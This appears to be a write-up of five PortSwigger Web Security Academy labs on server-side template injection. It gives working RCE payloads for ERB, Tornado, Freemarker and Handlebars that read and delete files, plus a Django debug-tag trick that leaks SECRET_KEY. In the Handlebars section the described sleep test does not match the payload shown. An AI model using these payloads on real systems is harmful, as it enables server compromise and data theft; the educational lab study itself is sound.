# SSTI - PortSwigger Web Security Academy

![SSTI](images/overview/ssti.png)

﷽

## Concept

Server-Side Template Injection (SSTI) occurs when user input is embedded into a server-side template and executed by the template engine. Unlike client-side template injection, SSTI executes on the server, often leading to remote code execution (RCE), information disclosure, or full server compromise. The impact depends on the template engine in use (e.g. Jinja2, Freemarker, Handlebars, Twig, ERB) and whether the sandbox can be escaped.

Prevention involves avoiding user input in templates, using logic-less templates, sandboxing the template engine, and strict input validation/sandboxing.

---

<details>
<summary>1. Basic SSTI</summary>

**Screenshots:**

![Message parameter baseline](images/01-basic-ssti/01-message-parameter-baseline.png)
![Test 7x7 returns 49](images/01-basic-ssti/02-test-7x7-returns-49.png)
![System id RCE](images/01-basic-ssti/03-system-id-rce.png)
![System ls home carlos](images/01-basic-ssti/04-system-ls-home-carlos.png)
![System cat morale txt](images/01-basic-ssti/05-system-cat-morale-txt.png)
![System rm morale txt](images/01-basic-ssti/06-system-rm-morale-txt.png)

Baseline request:

```http
GET /?message=Unfortunately%20this%20product%20is%20out%20of%20stock HTTP/2
```

Testing template injection with `${7*7}`:

```http
GET /?message=${7*7} HTTP/2
```

Response returns `49`, confirming template execution.

RCE via `system("id")`:

```http
GET /?message=<%= system("id") %> HTTP/2
```

Listing Carlos's home directory:

```http
GET /?message=<%= system("ls /home/carlos") %> HTTP/2
```

Reading Carlos's morale file:

```http
GET /?message=<%= system("cat /home/carlos/morale.txt") %> HTTP/2
```

Deleting the morale file:

```http
GET /?message=<%= system("rm /home/carlos/morale.txt") %> HTTP/2
```

</details>

---

<details>
<summary>2. SSTI in code context</summary>

**Screenshots:**

![Login](images/02-ssti-in-code-context/00-login.png)
![My account preferred name](images/02-ssti-in-code-context/01-my-account-preferred-name.png)
![My account preferred name email](images/02-ssti-in-code-context/02-my-account-preferred-name-name.png)
![Burp user name](images/02-ssti-in-code-context/03-burp-user-name.png)
![Blog author empty user name](images/02-ssti-in-code-context/04-blog-author-empty-user-name.png)
![Burp user first name](images/02-ssti-in-code-context/05-burp-user-first-name.png)
![Blog author peter](images/02-ssti-in-code-context/06-blog-author-peter.png)
![My account preferred name nickname](images/02-ssti-in-code-context/07-my-account-preferred-name-nickname.png)
![Burp user nickname](images/02-ssti-in-code-context/08-burp-user-nickname.png)
![Burp user nickname full request](images/02-ssti-in-code-context/09-burp-user-nickname-full-request.png)
![Blog author nickname](images/02-ssti-in-code-context/10-blog-author-nickname.png)
![Syntax error nickname 7x7](images/02-ssti-in-code-context/11-syntax-error-nickname-7x7.png)
![Inject expression minus 49](images/02-ssti-in-code-context/12-inject-expression-minus-49.png)
![System whoami](images/02-ssti-in-code-context/13-system-whoami.png)
![System ls la home carlos](images/02-ssti-in-code-context/14-system-ls-la-home-carlos.png)
![System cat morale txt](images/02-ssti-in-code-context/15-system-cat-morale-txt.png)
![System rm morale txt](images/02-ssti-in-code-context/16-system-rm-morale-txt.png)

The lab has SSTI in a code context where the `nickname` parameter is embedded into a Tornado template. Changing the blog author display name to a nickname triggers template execution.

Syntax error confirms injection with `7*7`:

```
Internal Server Error
No handlers could be found for logger "tornado.application"
Traceback (most recent call last):
  File "<string>", line 15, in <module>
  File "/usr/local/lib/python2.7/dist-packages/tornado/template.py", line 317, in __init__
```

Injecting `7*7` via nickname results in `HotdOg-49` (the expression `7*7` evaluated to 49).

RCE via `system("whoami")`, `system("ls -la /home/carlos")`, `system("cat /home/carlos/morale.txt")`, and `system("rm /home/carlos/morale.txt")` rendered in blog comments.

</details>

---

<details>
<summary>3. Identifying template engines</summary>

**Screenshots:**

![Lab landing](images/03-identifying-template-engines/01-lab-landing.png)
![Product template preview](images/03-identifying-template-engines/02-product-template-preview.png)
![Template input html preview](images/03-identifying-template-engines/03-template-input-html-preview.png)
![Freemarker debug error execute method](images/03-identifying-template-engines/04-freemarker-debug-error-execute-method.png)
![SSTI detection 7x7 equals 49](images/03-identifying-template-engines/05-ssti-detection-7x7-equals-49.png)
![Freemarker identify assign name](images/03-identifying-template-engines/06-freemarker-identify-assign-name.png)
![RCE id command](images/03-identifying-template-engines/07-rce-id-command.png)
![Whoami carlos](images/03-identifying-template-engines/08-whoami-carlos.png)
![Ls home carlos morale txt](images/03-identifying-template-engines/09-ls-home-carlos-morale-txt.png)
![Cat morale flag](images/03-identifying-template-engines/10-cat-morale-flag.png)
![Rm morale cleanup](images/03-identifying-template-engines/11-rm-morale-cleanup.png)

The lab uses Freemarker template engine. Template input is reflected via `/product/template?productid=1`.

Freemarker debug/error reveals the template engine. Identification probe `${7*7}` returns `49`.

Freemarker-specific identification:

```freemarker
<#assign name="freemarker">
```

RCE via Freemarker:

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

Reading files:

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("whoami")}
${ex("ls /home/carlos")}
${ex("cat /home/carlos/morale.txt")}
${ex("rm /home/carlos/morale.txt")}
```

</details>

---

<details>
<summary>4. Exploiting unknown template languages</summary>

**Screenshots:**

![Baseline message out of stock](images/04-exploiting-unknown-template-languages/01-baseline-message-out-of-stock.png)
![Baseline response 200 plain message](images/04-exploiting-unknown-template-languages/02-baseline-response-200-plain-message.png)
![Fingerprint probe handlebars parse error](images/04-exploiting-unknown-template-languages/03-fingerprint-probe-handlebars-parse-error.png)
![URL encode handlebars payload sleep 10](images/04-exploiting-unknown-template-languages/04-url-encode-handlebars-payload-sleep-10.png)
![Exec sleep 10 response 10283 millis](images/04-exploiting-unknown-template-languages/05-exec-sleep-10-response-10283-millis.png)
![Exec cat home carlos morale txt](images/04-exploiting-unknown-template-languages/06-exec-cat-home-carlos-morale-txt.png)
![Exec rm home carlos morale txt](images/04-exploiting-unknown-template-languages/07-exec-rm-home-carlos-morale-txt.png)

The lab uses an unknown template language (Handlebars). A fingerprint probe causes a parse error, identifying Handlebars.

Handlebars RCE payload (URL-encoded):

```
{{#with "s" as |string|}}
{{#with "e"}}
{{#with split as |conslist|}}
{{this.pop}}
{{this.push "constructor"}}
{{this.pop}}
{{#with "string".split as |codelist|}}
{{this.pop}}
{{this.push "return require('child_process').exec('cat /home/carlos/morale.txt')"}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

Response takes ~10283ms (10-second delay via `sleep`), confirming blind RCE.

Reading the morale file:

```handlebars
{{#with "s" as |string|}}
{{#with "e"}}
{{#with split as |conslist|}}
{{this.pop}}
{{this.push "constructor"}}
{{this.pop}}
{{#with "string".split as |codelist|}}
{{this.pop}}
{{this.push "return require('child_process').exec('cat /home/carlos/morale.txt')"}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

Deleting the morale file:

```handlebars
{{#with "s" as |string|}}
{{#with "e"}}
{{#with split as |conslist|}}
{{this.pop}}
{{this.push "constructor"}}
{{this.pop}}
{{#with "string".split as |codelist|}}
{{this.pop}}
{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt')"}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

</details>

---

<details>
<summary>5. Information disclosure via user-supplied objects</summary>

**Screenshots:**

![Login content manager](images/05-information-disclosure-user-supplied-objects/01-login-content-manager.png)
![My account content manager](images/05-information-disclosure-user-supplied-objects/02-my-account-content-manager.png)
![Product list snow delivered](images/05-information-disclosure-user-supplied-objects/03-product-list-snow-delivered.png)
![Product detail snow edit template](images/05-information-disclosure-user-supplied-objects/04-product-detail-snow-edit-template.png)
![Edit template product description](images/05-information-disclosure-user-supplied-objects/05-edit-template-product-description.png)
![Fingerprint probe django template syntax error](images/05-information-disclosure-user-supplied-objects/06-fingerprint-probe-django-template-syntax-error.png)
![Debug tag dumps template context](images/05-information-disclosure-user-supplied-objects/07-debug-tag-dumps-template-context.png)
![Settings secret key disclosed](images/05-information-disclosure-user-supplied-objects/08-settings-secret-key-disclosed.png)

The lab uses Django template engine with user-supplied objects. Logging in as `content-manager` allows editing product templates.

Fingerprint probe with Django template syntax causes an error, identifying Django.

Using the `{% debug %}` tag dumps the template context, exposing the `settings` object including `SECRET_KEY`.

```django
{% debug %}
```

The `SECRET_KEY` is disclosed, which can be used to forge session cookies and escalate privileges.

</details>
